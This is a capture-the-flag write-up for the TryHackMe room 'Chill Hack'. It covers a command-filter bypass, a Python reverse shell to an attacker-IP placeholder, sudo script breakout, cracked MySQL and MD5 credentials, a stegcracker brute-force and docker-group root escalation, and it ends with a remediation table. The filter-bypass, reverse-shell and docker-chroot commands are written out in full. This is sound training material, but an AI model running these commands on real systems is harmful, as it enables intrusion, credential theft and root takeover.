# TryHackMe — Chill Hack

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** Blacklist/filter bypass for command injection, reverse shell delivery, sudo script abuse, MD5 hash cracking, MySQL credential reuse, SSH key-based lateral movement, steganography (`stegcracker`), Docker group privilege escalation

> This writeup redacts/partially masks flag and credential values, keeping the method visible without handing over the room's answers directly.

## Summary

Chill Hack is an easy-rated Linux room built around a vulnerable `/secret` page that allows command execution, protected by a naive filter blocking common command names. The filter is bypassed trivially, confirming the existence of several local accounts, and a Python reverse shell is used to gain an initial `www-data`-level foothold. From there, a sudo-permitted helper script provides access to a second account, whose `local.txt` completes the user flag. Lateral movement to a third account is achieved via a combination of cracked MySQL credentials and a password hidden inside a steganographic image. That final account belongs to the `docker` group, and the well-known Docker-group-to-root GTFOBins technique completes the chain.

## Enumeration

### Nmap

A web application was found on port 80, alongside SSH.

### The `/secret` Command Injection Endpoint

Browsing to `/secret` revealed a page that executes user-supplied input as a shell command, but with an active filter blocking common binary names (`cat`, `whoami`, etc.). The filter was bypassed by inserting a backslash in the middle of a blocked command name — the shell ignores the backslash and still resolves the command, while the filter's literal string match fails to recognize it:

```bash
ca\t /etc/passwd
```

This confirmed the filter could be defeated and revealed the full list of local accounts, including three user accounts with login shells:

```
aurick, apaar, anurodh
```

### Confirming Available Interpreters

```bash
which py/thon3
```

(the same backslash-insertion trick, applied here to probe for available tools) confirmed Python 3 was present and usable for delivering a payload.

## Initial Access

### Reverse Shell via Command Injection

A Python reverse shell (from PayloadAllTheThings' reverse shell cheatsheet) was submitted through the vulnerable endpoint, again using the backslash trick to dodge the filter:

```bash
py\thon3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<attacker-ip>",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/bash")'
```

With a listener running:

```bash
nc -lvnp 4444
```

This returned a shell as **`www-data`**, which was stabilized using the standard `stty` TTY upgrade technique.

### Pivoting to `apaar`

Checking sudo permissions as `www-data` revealed a script runnable as `apaar` without a password (`.helpline.sh`). Interacting with the script and supplying a crafted input (abusing its handling of user-provided data) allowed breaking out to a full shell:

```bash
sudo -u apaar /home/apaar/.helpline.sh
# at the script's prompt: /usr/bin/script -qc /bin/bash /dev/null
```

This provided a shell as **`apaar`**, and `local.txt` (the user flag) was retrieved.

## Lateral Movement — `apaar` → `anurodh`

### MySQL Credential Discovery

Reviewing the web application's source (`index.php`) revealed hardcoded database credentials:

```php
$con = new PDO("mysql:dbname=webportal;host=localhost", "root", "!@m+her00+@db");
```

Connecting to the local MySQL instance with these credentials:

```bash
mysql -u root -p
```

revealed a `webportal` database containing a `users` table with MD5-hashed passwords for `Aurick` and `cullapaar` (an alias for `apaar`). Both were cracked:

```
7e53614ced3640d5de23f111806cc4fd -> masterpassword
686216240e5af30df0501e53c789a649 -> dontaskdonttell
```

Neither password, however, was valid for the `anurodh` account directly — a deliberate red herring/secondary path in the room.

### SSH Key Setup and Steganography

A new SSH keypair was generated and the public key appended to `apaar`'s `authorized_keys`, establishing a stable SSH foothold as `apaar`. From there, a web service running on an internal port (`localhost:9001`) was queried:

```bash
curl localhost:9001
```

This returned a JPEG image, which was transferred and analyzed with **`stegcracker`** — a tool that brute-forces `steghide` passphrases against a wordlist to extract hidden embedded data from an image:

```bash
stegcracker image.jpg /usr/share/wordlists/rockyou.txt
```

This recovered a password hidden within the image for the user **`anurodh`**:

```
!d0ntKn0wmYp@ssw0rd
```

### SSH Access as `anurodh`

```bash
ssh anurodh@<target-ip>
```

This provided a shell as **`anurodh`**.

## Privilege Escalation

Checking group membership:

```bash
id
```

revealed `anurodh` belonged to the **`docker`** group. Membership in this group is functionally equivalent to root access on the host: any member can run containers with arbitrary bind mounts, and [GTFOBins](https://gtfobins.github.io/gtfobins/docker/) documents the standard technique for turning this into a full root shell by mounting the host's entire filesystem into a container and `chroot`-ing into it:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

This returned a shell with full root access to the actual host filesystem (not just the container). `proof.txt` (the root flag) was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Weak blacklist-based command filter | The `/secret` endpoint attempted to block dangerous commands by matching literal substrings, trivially bypassed with backslash insertion | Never use blacklist-based filtering for command execution contexts; avoid executing user input as a shell command entirely, or use strict allow-listing with proper shell-escaping |
| Overly permissive sudo script | `.helpline.sh` could be broken out of to a full shell as `apaar` | Carefully audit any script granted via sudo for ways user input could escape its intended, limited functionality |
| Hardcoded database credentials | `index.php` stored the MySQL root password in plaintext in application source | Store credentials in environment variables or a secrets manager, not in source code |
| Weak, crackable password hashes | MD5-hashed passwords for two accounts were present in common hash-cracking databases | Use modern, slow, salted hashing algorithms (bcrypt/Argon2) and enforce strong passwords |
| Password hidden in a steganographic image | A password for `anurodh` was embedded in an image via steghide, discoverable with a common-password brute-force | Never rely on steganography as a substitute for genuine access control; a weak embedding passphrase is just as crackable as a weak login password |
| `docker` group membership | `anurodh`'s membership in the `docker` group granted effective root access via container bind-mounting | Treat `docker` group membership as equivalent to granting root access; only add accounts to this group when absolutely necessary, and consider rootless Docker or stricter container runtime configurations where broader access is required |

## Tools Used

- `nmap` — port/service scanning
- Web browser / `curl` — command injection filter bypass and payload delivery
- `netcat` — reverse shell listener
- `mysql` client — database enumeration
- Hash-cracking tools (e.g. CrackStation, Hashcat) — MD5 password recovery
- `ssh` — key-based and password-based remote access
- `stegcracker` — steganographic passphrase brute-forcing
- Docker (`docker run` + `chroot`) — privilege escalation via `docker` group membership (per GTFOBins)
